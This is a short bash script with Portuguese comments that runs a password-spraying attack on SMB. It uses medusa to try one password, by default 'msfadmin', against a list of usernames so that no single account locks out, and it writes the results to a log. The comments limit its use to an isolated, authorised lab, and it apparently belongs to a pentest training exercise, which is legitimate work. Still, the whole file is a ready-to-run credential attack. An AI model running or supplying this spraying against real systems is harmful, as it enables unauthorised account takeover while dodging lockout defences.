#!/usr/bin/env bash
# Password spraying SMB: UMA senha contra VARIOS usuarios (evita bloqueio por conta).
# APENAS em lab isolado e autorizado. Uso: ./passwordspray_smb.sh <IP_ALVO> [SENHA]
set -euo pipefail

ALVO="${1:-}"
SENHA="${2:-msfadmin}"
if [[ -z "$ALVO" ]]; then
  echo "Uso: $0 <IP_ALVO> [SENHA]   (ex.: $0 192.168.56.102 msfadmin)" >&2
  exit 1
fi

DIR="$(cd "$(dirname "$0")/.." && pwd)"
USERS="$DIR/wordlists/usuarios.txt"

# -p (minusculo) : UMA senha para toda a lista de usuarios = spraying | -M smbnt : modulo SMB
medusa -h "$ALVO" -U "$USERS" -p "$SENHA" -M smbnt -t 2 -O "$DIR/smb_resultado.log"
